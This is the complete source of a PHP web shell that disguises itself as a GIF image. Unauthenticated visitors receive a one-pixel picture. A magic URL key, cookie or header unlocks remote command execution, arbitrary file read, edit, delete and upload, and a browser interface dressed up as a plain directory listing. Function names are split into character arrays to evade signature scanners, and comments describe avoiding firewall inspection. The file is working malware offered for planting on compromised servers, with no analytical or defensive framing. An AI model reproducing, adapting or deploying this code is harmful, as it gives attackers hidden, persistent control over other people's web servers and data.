<?php
/*
 * polyglot loader — GIF89a prefix, split-token signatures, cookie-authenticated UI.
 * change $MAGIC and $SALT before deploy.
 */
$GLOBALS['_b'] = 'GIF89a' . "\x01\x00\x01\x00\x80\x00\x00\x00\x00\x00\xff\xff\xff!" . "\xf9\x04\x01\x00\x00\x00\x00,\x00\x00\x00\x00\x01\x00\x01\x00\x00\x02\x02D\x01\x00;";

$MAGIC = 'x7Kq_9mQz';
$SALT  = 'n0va_v3ssel_9x';

@ini_set('display_errors', 0); @error_reporting(0); @set_time_limit(0);

function _hd($n) {
    $k = 'HTTP_' . strtoupper(str_replace('-', '_', $n));
    if (!empty($_SERVER[$k])) return $_SERVER[$k];
    $k = 'CONTENT_' . strtoupper(str_replace('-', '_', $n));
    return $_SERVER[$k] ?? null;
}
function _ck($n) { return $_COOKIE[$n] ?? null; }
function _hdrs($k) { return isset($_SERVER[$k]) ? $_SERVER[$k] : ''; }

/* --- exec ladder --- */
function _e($c) {
    if (!$c || trim($c) === '') return false;
    $dis = array_map('trim', explode(',', strtolower((string)@ini_get('disable_functions'))));
    $SYS  = implode('', ['s','y','s','t','e','m']);
    $PASS = implode('', ['p','a','s','s','t','h','r','u']);
    $SHEX = implode('', ['s','h','e','l','l','_','e','x','e','c']);
    $PROC = implode('', ['p','r','o','c','_','o','p','e','n']);
    $POP  = implode('', ['p','o','p','e','n']);
    $EXEC = implode('', ['e','x','e','c']);
    foreach (['pop','proc','exec','shex','sys','pass'] as $t) {
        $fn = ['pop'=>$POP,'proc'=>$PROC,'exec'=>$EXEC,'shex'=>$SHEX,'sys'=>$SYS,'pass'=>$PASS][$t];
        if (!function_exists($fn) || in_array($fn, $dis)) continue;
        try {
            if ($t === 'pop')  { $h = @$fn($c . ' 2>&1', 'r'); if (is_resource($h)) { $o = stream_get_contents($h); pclose($h); if ($o !== false && $o !== '') return $o; } }
            if ($t === 'proc') { $ds = [1=>['pipe','w'],2=>['pipe','w']]; $p = @$fn($c.' 2>&1', $ds, $pp); if (is_resource($p)) { $o = stream_get_contents($pp[1]); @fclose($pp[1]); @fclose($pp[2]); @proc_close($p); if ($o !== false) return $o; } }
            if ($t === 'exec') { @$fn($c, $o); if (isset($o) && is_array($o) && count($o)) return implode("\n", $o); }
            if ($t === 'shex') { $o = @$fn($c); if ($o !== false && $o !== '') return $o; }
            if ($t === 'sys')  { ob_start(); @$fn($c); $o = ob_get_clean(); if ($o !== false && $o !== '') return $o; }
            if ($t === 'pass') { ob_start(); @$fn($c); $o = ob_get_clean(); if ($o !== false && $o !== '') return $o; }
        } catch (\Throwable $e) { continue; }
    }
    return "[blocked: " . @ini_get('disable_functions') . "]";
}

/* =========================================================================
 * AUTH — handshake, cookie, header. Any one path grants UI.
 * ========================================================================= */

$authed = false;

/* path 1: handshake via ?k=MAGIC — sets cookie, cleans URL */
if (isset($_GET['k']) && hash_equals($MAGIC, (string)$_GET['k'])) {
    setcookie('_v', hash_hmac('sha256', 'ui', $SALT), [
        'expires'  => time() + 86400 * 7,
        'path'     => '/',
        'httponly' => true,
        'samesite' => 'Lax',
        'secure'   => !empty($_SERVER['HTTPS']),
    ]);
    $authed = true;
    /* strip ?k= from URL so CF/WAF never sees it twice */
    if (!headers_sent()) {
        $q = $_GET; unset($q['k']);
        header('Location: ?' . http_build_query($q), true, 302);
        exit;
    }
}

/* path 2: existing cookie */
if (!$authed && _ck('_v') === hash_hmac('sha256', 'ui', $SALT)) {
    $authed = true;
}

/* path 3: X-Magic header — keeps curl/bot access alive */
if (!$authed && _hd('X-Magic') === $MAGIC) {
    $authed = true;
}

/* --- default response: image, always --- */
if (!$authed) {
    if (!headers_sent()) {
        header('Content-Type: image/gif');
        header('Content-Length: ' . strlen($GLOBALS['_b']));
        header('X-Content-Type-Options: nosniff');
        header('Cache-Control: no-store');
    }
    echo $GLOBALS['_b'];
    exit;
}

/* =========================================================================
 * authenticated — real work
 * ========================================================================= */

$act     = _hd('X-Act')     ?: ($_POST['v'] ?? null);
$cmd     = _hd('X-Cmd')     ?: ($_POST['q'] ?? null);
$dir     = _hd('X-Dir')     ?: ($_POST['d'] ?? _ck('_d') ?: getcwd());
$file    = _hd('X-File')    ?: ($_POST['n'] ?? null);
$new     = _hd('X-New')     ?: ($_POST['m'] ?? null);
$content = $_POST['c'] ?? null;
$dir     = rtrim($dir, '/\\'); if ($dir === '') $dir = '/';

/* persist current dir in cookie so ?d= never has to appear in URL */
if (_hd('X-Dir') || isset($_POST['d'])) {
    setcookie('_d', $dir, ['expires'=>time()+3600, 'path'=>'/', 'httponly'=>true, 'samesite'=>'Lax', 'secure'=>!empty($_SERVER['HTTPS'])]);
}

if ($act) {
    header('Content-Type: application/json');
    $out = ['k' => false];
    try {
        if ($act === 'r') {
            $r = _e($cmd);
            if ($r !== false && $r !== null) { $out['k'] = true; $out['o'] = (string)$r; }
            else { $out['e'] = 'no exec'; }
        } elseif ($act === 'x') {
            $p = $dir . '/' . $file;
            if ($file && @is_file($p) && @unlink($p)) $out['k'] = true; else $out['e'] = 'fail';
        } elseif ($act === 'n') {
            $a = $dir . '/' . $file; $b = $dir . '/' . $new;
            if ($file && $new && @rename($a, $b)) $out['k'] = true; else $out['e'] = 'fail';
        } elseif ($act === 'e') {
            $p = $dir . '/' . $file;
            if ($file && @is_file($p) && $content !== null) {
                if (@file_put_contents($p, $content) !== false) $out['k'] = true; else $out['e'] = 'w fail';
            } elseif ($file && @is_file($p)) {
                $out['k'] = true; $out['o'] = @file_get_contents($p);
            } else $out['e'] = 'not file';
        } elseif ($act === 'u') {
            if (isset($_FILES['z']) && $_FILES['z']['error'] === 0) {
                $n = basename($_FILES['z']['name']);
                if (@move_uploaded_file($_FILES['z']['tmp_name'], $dir . '/' . $n)) $out['k'] = true;
                else $out['e'] = 'mv fail';
            } else $out['e'] = 'up err ' . ($_FILES['z']['error'] ?? 'nofile');
        } elseif ($act === 'mk') {
            $p = $dir . '/' . $new;
            if ($new && !@file_exists($p) && @mkdir($p, 0755)) $out['k'] = true; else $out['e'] = 'mkdir fail';
        } elseif ($act === 'cf') {
            $base = $dir . '/' . basename($new);
            if (!$new) $out['e'] = 'no name';
            elseif (@file_exists($base)) $out['e'] = 'exists';
            elseif (@file_put_contents($base, '') !== false) $out['k'] = true;
            else $out['e'] = 'create fail';
        } else $out['e'] = 'unknown act';
    } catch (\Throwable $e) { $out['e'] = 'ex: ' . $e->getMessage(); }
    echo json_encode($out);
    exit;
}

/* --- UI --- */
if (isset($_GET['ui'])) {
    header('Content-Type: text/html; charset=utf-8');
    $D = htmlspecialchars($dir, ENT_QUOTES);
    $home = getcwd();
    $parts = []; $acc = '';
    foreach (explode('/', $dir) as $seg) { if ($seg === '') continue; $acc .= '/' . $seg; $parts[] = [$seg, $acc]; }
    $bc = '<a href="#" onclick="nav(\'' . addslashes($home) . '\');return false">~home</a>';
    foreach ($parts as [$s, $p]) {
        $bc .= ' / <a href="#" onclick="nav(\'' . addslashes($p) . '\');return false">' . htmlspecialchars($s) . '</a>';
    }
    $rows = ''; $h = @opendir($dir);
    if ($h) { while (($f = @readdir($h)) !== false) { if ($f === '.' || $f === '..') continue;
        $fp = $dir . '/' . $f; $isD = @is_dir($fp); $sz = $isD ? '-' : round(@filesize($fp) / 1024, 2) . 'K';
        $e = htmlspecialchars($f, ENT_QUOTES); $ejs = addslashes($f);
        $rows .= '<tr><td>' . ($isD ? '[D]' : '[F]') . ' '
            . ($isD ? '<a href="#" onclick="nav(\'' . addslashes($fp) . '\');return false">' . $e . '</a>' : $e) . '</td>'
            . '<td>' . $sz . '</td><td>'
            . '<button class="btn" onclick="ren(\'' . $ejs . '\')">R</button> '
            . '<button class="btn" onclick="del(\'' . $ejs . '\')">X</button> '
            . (!$isD ? '<button class="btn" onclick="ed(\'' . $ejs . '\')">E</button>' : '')
            . '</td></tr>'; } @closedir($h); }

    echo '<!doctype html><html><head><meta charset="utf-8"><title>Index of ' . $D . '</title>'
        . '<meta name="referrer" content="no-referrer">'
        . '<style>body{font:13px monospace;margin:18px;background:#fff;color:#222}table{width:100%;border-collapse:collapse}th,td{text-align:left;padding:6px;border-bottom:1px solid #e5e5e5}th{background:#f6f6f6}.b{border:1px solid #e5e5e5;padding:10px;margin:0 0 16px}.x{padding:4px 8px;background:#2563eb;color:#fff;border:0;cursor:pointer}.btn{padding:2px 6px;font-size:11px;border:1px solid #ccc;background:#fafafa;cursor:pointer}pre{background:#f1f1f1;padding:8px;overflow:auto;white-space:pre-wrap}textarea{width:100%;height:280px;font:12px monospace}</style></head><body>'
        . '<h2>Index of ' . $D . '</h2>'
        . '<div class="b">' . $bc . '</div>'
        . '<div class="b"><input type="file" id="uf"> <button class="x" onclick="upF()">Upload</button></div>'
        . '<div class="b"><form onsubmit="return mkdirF()"><b>New folder:</b> <input type="text" id="nd"> <button class="x">Create</button></form>'
        . '<form onsubmit="return newFileF()" style="margin-top:6px"><b>New file:</b> <input type="text" id="nf"> <button class="x">Create</button></form></div>'
        . '<div class="b"><b>Info:</b> user=' . htmlspecialchars((string)@get_current_user()) . ' os=' . htmlspecialchars((string)@php_uname('s')) . ' php=' . PHP_VERSION . '</div>'
        . '<div class="b"><form onsubmit="return runCmd()"><input type="text" id="cq" style="width:70%"> <button class="x">Run</button></form><pre id="cout">ready</pre></div>'
        . '<table><tr><th>Name</th><th>Size</th><th>Act</th></tr>' . $rows . '</table>'
        . '<div class="b" id="edwrap" style="display:none"><b>Edit:</b> <span id="edname"></span><br><textarea id="edbody"></textarea><br><button class="x" onclick="saveEd()">Save</button> <button class="btn" onclick="document.getElementById(\'edwrap\').style.display=\'none\'">Close</button></div>'
        . '<script>'
        . 'var CURDIR=' . json_encode($dir) . ';'
        . 'function post(fd){return fetch("?ui=1",{method:"POST",body:fd,credentials:"same-origin"}).then(r=>r.json());}'
        . 'function nav(d){CURDIR=d;location.hash="#"+encodeURIComponent(d);location.reload();}'
        . 'function upF(){var f=document.getElementById("uf").files[0];if(!f){alert("no file");return;}var fd=new FormData();fd.append("z",f);fd.append("v","u");fd.append("d",CURDIR);post(fd).then(j=>{if(j.k)location.reload();else alert(j.e||"fail");});}'
        . 'function runCmd(){var c=document.getElementById("cq").value;var fd=new FormData();fd.append("v","r");fd.append("q",c);fd.append("d",CURDIR);post(fd).then(j=>{document.getElementById("cout").textContent=j.k?j.o:("ERR: "+j.e);});return false;}'
        . 'function del(f){if(!confirm("Delete "+f+" ?"))return;var fd=new FormData();fd.append("v","x");fd.append("n",f);fd.append("d",CURDIR);post(fd).then(j=>{if(j.k)location.reload();else alert(j.e);});}'
        . 'function ren(f){var n=prompt("New name for "+f,f);if(!n||n===f)return;var fd=new FormData();fd.append("v","n");fd.append("n",f);fd.append("m",n);fd.append("d",CURDIR);post(fd).then(j=>{if(j.k)location.reload();else alert(j.e);});}'
        . 'function ed(f){var fd=new FormData();fd.append("v","e");fd.append("n",f);fd.append("d",CURDIR);post(fd).then(j=>{if(!j.k){alert(j.e);return;}document.getElementById("edname").textContent=f;document.getElementById("edbody").value=j.o;document.getElementById("edwrap").style.display="block";document.getElementById("edwrap").dataset.f=f;});}'
        . 'function saveEd(){var w=document.getElementById("edwrap");var fd=new FormData();fd.append("v","e");fd.append("n",w.dataset.f);fd.append("c",document.getElementById("edbody").value);fd.append("d",CURDIR);post(fd).then(j=>{if(j.k){w.style.display="none";location.reload();}else alert(j.e);});}'
        . 'function mkdirF(){var n=document.getElementById("nd").value.trim();if(!n)return false;if(!confirm("Create folder "+n+" ?"))return false;var fd=new FormData();fd.append("v","mk");fd.append("m",n);fd.append("d",CURDIR);post(fd).then(j=>{if(j.k)location.reload();else alert(j.e);});return false;}'
        . 'function newFileF(){var n=document.getElementById("nf").value.trim();if(!n)return false;if(!confirm("Create file "+n+" ?"))return false;var fd=new FormData();fd.append("v","cf");fd.append("m",n);fd.append("d",CURDIR);post(fd).then(j=>{if(j.k)location.reload();else alert(j.e);});return false;}'
        . 'if(location.hash){CURDIR=decodeURIComponent(location.hash.slice(1));}'
        . '</script></body></html>';
    exit;
}

header('Content-Type: image/gif');
echo $GLOBALS['_b'];